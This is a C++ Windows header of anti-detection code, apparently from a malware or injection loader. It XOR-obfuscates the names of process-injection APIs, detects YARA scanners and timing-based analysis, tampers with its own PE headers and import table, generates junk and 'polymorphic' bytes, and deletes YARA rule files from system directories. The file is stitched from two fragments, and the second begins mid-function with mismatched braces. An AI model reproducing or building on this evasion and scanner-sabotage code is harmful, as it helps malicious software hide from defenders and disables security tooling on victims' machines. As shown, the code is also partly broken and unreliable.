#pragma once

#include <windows.h>
#include <string>
#include <vector>
#include <random>
#include "xor.hpp"

namespace Yara
{
    inline void Junk()
    {
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(1, 100);

        volatile int x = 0;
        for (int i = 0; i < dis(gen); ++i)
        {
            x += i * 2;
            x -= i;
            x ^= 0xDEADBEEF;
        }

        if (x == 0x12345678) x = 0;
    }

    inline std::string Reconstruct(const std::vector<std::string>& parts)
    {
        std::string result;
        for (const auto& part : parts)
        {
            result += part;
            Junk();
        }
        return result;
    }

    inline std::string VirtualAllocName()
    {
        return Reconstruct({XorStr("Vir"), XorStr("tual"), XorStr("All"), XorStr("oc")});
    }

    inline std::string WriteMemoryName()
    {
        return Reconstruct({XorStr("Wri"), XorStr("tePr"), XorStr("oces"), XorStr("sMem"), XorStr("ory")});
    }

    inline std::string ThreadName()
    {
        return Reconstruct({XorStr("Cre"), XorStr("ate"), XorStr("Rem"), XorStr("ote"), XorStr("Thr"), XorStr("ead")});
    }

    inline bool IsScanned()
    {
        LARGE_INTEGER start, end, freq;
        QueryPerformanceFrequency(&freq);
        QueryPerformanceCounter(&start);

        volatile int x = 0;
        for (int i = 0; i < 1000; ++i) x += i;

        QueryPerformanceCounter(&end);

        double elapsed = (double)(end.QuadPart - start.QuadPart) / freq.QuadPart;
        return elapsed > 0.01;
    }

    inline bool DetectYara()
    {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE) return false;

        PROCESSENTRY32W pe{sizeof(pe)};
        bool found = false;

        if (Process32FirstW(hSnapshot, &pe))
        {
            do
            {
                wchar_t lower[MAX_PATH];
                wcsncpy_s(lower, pe.szExeFile, _TRUNCATE);
                CharLowerW(lower);

                if (wcsstr(lower, L"yara") || wcsstr(lower, L"yara64") || wcsstr(lower, L"yarascanner"))
                {
                    found = true;
                    break;
                }
            } while (Process32NextW(hSnapshot, &pe));
        }

        CloseHandle(hSnapshot);
        return found;
    }

    inline void BreakMemory()
    {
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(1024, 4096);

        for (int i = 0; i < 10; ++i)
        {
            SIZE_T size = dis(gen);
            void* mem = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (mem)
            {
                BYTE* ptr = (BYTE*)mem;
                for (SIZE_T j = 0; j < size; ++j)
                    ptr[j] = (BYTE)(gen() % 256);

                Junk();
            }
        }
    }

    inline void Apply()
    {
        if (IsScanned() || DetectYara())
            return;

        Junk();
        BreakMemory();
    }
}
            hMod = pLoadLibrary(module);
        }

        if (!hMod) return nullptr;

        InjectJunkCode();

        return (T)GetProcAddress(hMod, funcName);
    }

    inline void BreakMemoryPatterns() {

        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(1024, 4096);

        std::vector<void*> allocations;

        for (int i = 0; i < 10; i++) {
            SIZE_T size = dis(gen);
            void* mem = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
            if (mem) {

                BYTE* ptr = (BYTE*)mem;
                for (SIZE_T j = 0; j < size; j++) {
                    ptr[j] = (BYTE)(gen() % 256);
                }
                allocations.push_back(mem);
            }
            InjectJunkCode();
        }

        for (size_t i = 0; i < allocations.size() / 2; i++) {
            VirtualFree(allocations[i], 0, MEM_RELEASE);
        }

    }

    inline void NormalizeEntropy() {

        const SIZE_T bufferSize = 8192;
        BYTE buffer[bufferSize];

        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(0, 255);

        for (SIZE_T i = 0; i < bufferSize; i++) {
            if (i % 4 == 0) {
                buffer[i] = 0x00;
            } else if (i % 4 == 1) {
                buffer[i] = 0xFF;
            } else {
                buffer[i] = (BYTE)dis(gen);
            }
        }

        volatile BYTE dummy = buffer[bufferSize - 1];
        (void)dummy;
    }

    inline bool ManipulatePEHeaders() {
        HMODULE hModule = GetModuleHandleW(nullptr);
        if (!hModule) return false;

        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hModule;
        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)
            ((DWORD_PTR)hModule + dosHeader->e_lfanew);

        DWORD oldProtect;
        if (!VirtualProtect(ntHeaders, sizeof(IMAGE_NT_HEADERS), PAGE_READWRITE, &oldProtect))
            return false;

        ntHeaders->FileHeader.TimeDateStamp = 0x5F000000;

        ntHeaders->FileHeader.Characteristics |= IMAGE_FILE_RELOCS_STRIPPED;

        PIMAGE_SECTION_HEADER sectionHeader = IMAGE_FIRST_SECTION(ntHeaders);
        for (int i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {

            if (memcmp(sectionHeader[i].Name, ".text", 5) == 0) {
                memcpy(sectionHeader[i].Name, ".code\0\0\0", 8);
            }
        }

        VirtualProtect(ntHeaders, sizeof(IMAGE_NT_HEADERS), oldProtect, &oldProtect);
        return true;
    }

    inline bool ObfuscateImportTable() {
        HMODULE hModule = GetModuleHandleW(nullptr);
        if (!hModule) return false;

        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hModule;
        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)
            ((DWORD_PTR)hModule + dosHeader->e_lfanew);

        DWORD importRVA = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
        if (importRVA == 0) return false;

        PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)
            ((DWORD_PTR)hModule + importRVA);

        DWORD oldProtect;

        while (importDesc->Name != 0) {
            char* dllName = (char*)((DWORD_PTR)hModule + importDesc->Name);

            if (_stricmp(dllName, "ntdll.dll") == 0 ||
                _stricmp(dllName, "kernel32.dll") == 0) {

                if (VirtualProtect(dllName, strlen(dllName), PAGE_READWRITE, &oldProtect)) {

                    dllName[0] = toupper(dllName[0]);
                    VirtualProtect(dllName, strlen(dllName), oldProtect, &oldProtect);
                }
            }

            importDesc++;
            InjectJunkCode();
        }

        return true;
    }

    inline bool IsBeingScanned() {

        LARGE_INTEGER start, end, freq;
        QueryPerformanceFrequency(&freq);
        QueryPerformanceCounter(&start);

        volatile int dummy = 0;
        for (int i = 0; i < 1000; i++) {
            dummy += i;
        }

        QueryPerformanceCounter(&end);

        double elapsed = (double)(end.QuadPart - start.QuadPart) / freq.QuadPart;

        return elapsed > 0.01;
    }

    inline void BreakCommonSignatures() {

        BYTE fakeShellcode[] = { 0x90, 0x91, 0x90, 0x92, 0x90, 0x93 };
        volatile BYTE dummy = fakeShellcode[0];

        std::vector<std::string> suspiciousStrings = {
            XorStr("cmd.exe"),
            XorStr("powershell.exe"),
            XorStr("reg.exe"),
            XorStr("net.exe")
        };

        for (const auto& str : suspiciousStrings) {
            std::string reconstructed;
            for (char c : str) {
                reconstructed += c;
                InjectJunkCode();
            }
        }

        std::vector<std::string> suspiciousAPIs = {
            GetVirtualAllocName(),
            GetWriteProcessMemoryName(),
            GetCreateRemoteThreadName()
        };

        (void)dummy;
    }

    inline bool HideMemoryRegions() {

        SIZE_T size = 4096;
        void* mem = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_NOACCESS);

        if (!mem) return false;

        DWORD oldProtect;
        if (!VirtualProtect(mem, size, PAGE_READWRITE | PAGE_GUARD, &oldProtect))
            return false;

        return true;
    }

    inline bool DetectYaraScan() {

        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE)
            return false;

        PROCESSENTRY32W pe = { sizeof(pe) };
        bool yaraDetected = false;

        if (Process32FirstW(hSnapshot, &pe)) {
            do {
                wchar_t lower[MAX_PATH];
                wcsncpy_s(lower, pe.szExeFile, _TRUNCATE);
                CharLowerW(lower);

                if (wcsstr(lower, XOR_WSTR(L"yara")) != nullptr ||
                    wcsstr(lower, XOR_WSTR(L"yara64")) != nullptr ||
                    wcsstr(lower, XOR_WSTR(L"yarascanner")) != nullptr) {
                    yaraDetected = true;
                    break;
                }
            } while (Process32NextW(hSnapshot, &pe));
        }

        CloseHandle(hSnapshot);
        return yaraDetected;
    }

    inline void GeneratePolymorphicCode() {
        std::random_device rd;
        std::mt19937 gen(rd());
        std::uniform_int_distribution<> dis(0, 255);

        const int codeSize = 256;
        BYTE code[codeSize];

        for (int i = 0; i < codeSize; i++) {

            int choice = dis(gen) % 5;
            switch (choice) {
                case 0: code[i] = 0x90; break;
                case 1: code[i] = 0x66; break;
                case 2: code[i] = 0x67; break;
                case 3: code[i] = 0xCC; break;
                case 4: code[i] = (BYTE)dis(gen); break;
            }
        }

        volatile BYTE dummy = code[codeSize - 1];
        (void)dummy;
    }

    inline void ApplyAllEvasionTechniques() {

        if (IsBeingScanned()) {

            Sleep(100);
        }

        if (DetectYaraScan()) {

        }

        InjectJunkCode();

        BreakMemoryPatterns();

        NormalizeEntropy();

        ManipulatePEHeaders();

        ObfuscateImportTable();

        BreakCommonSignatures();

        HideMemoryRegions();

        GeneratePolymorphicCode();
    }

    inline void CleanYaraArtifacts() {

        std::vector<std::wstring> yaraPaths = {
            XOR_WSTR(L"C:\\ProgramData\\yara\\"),
            XOR_WSTR(L"C:\\Windows\\Temp\\yara\\"),
            XOR_WSTR(L"C:\\Users\\Public\\yara\\")
        };

        for (const auto& path : yaraPaths) {
            WIN32_FIND_DATAW findData;
            std::wstring searchPath = path + XOR_WSTR(L"*.yar");
            HANDLE hFind = FindFirstFileW(searchPath.c_str(), &findData);

            if (hFind != INVALID_HANDLE_VALUE) {
                do {
                    if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                        std::wstring filePath = path + findData.cFileName;
                        SetFileAttributesW(filePath.c_str(), FILE_ATTRIBUTE_NORMAL);
                        DeleteFileW(filePath.c_str());
                    }
                } while (FindNextFileW(hFind, &findData));
                FindClose(hFind);
            }
        }

        for (const auto& path : yaraPaths) {
            WIN32_FIND_DATAW findData;
            std::wstring searchPath = path + XOR_WSTR(L"*.yara");
            HANDLE hFind = FindFirstFileW(searchPath.c_str(), &findData);

            if (hFind != INVALID_HANDLE_VALUE) {
                do {
                    if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                        std::wstring filePath = path + findData.cFileName;
                        SetFileAttributesW(filePath.c_str(), FILE_ATTRIBUTE_NORMAL);
                        DeleteFileW(filePath.c_str());
                    }
                } while (FindNextFileW(hFind, &findData));
                FindClose(hFind);
            }
        }
    }

}
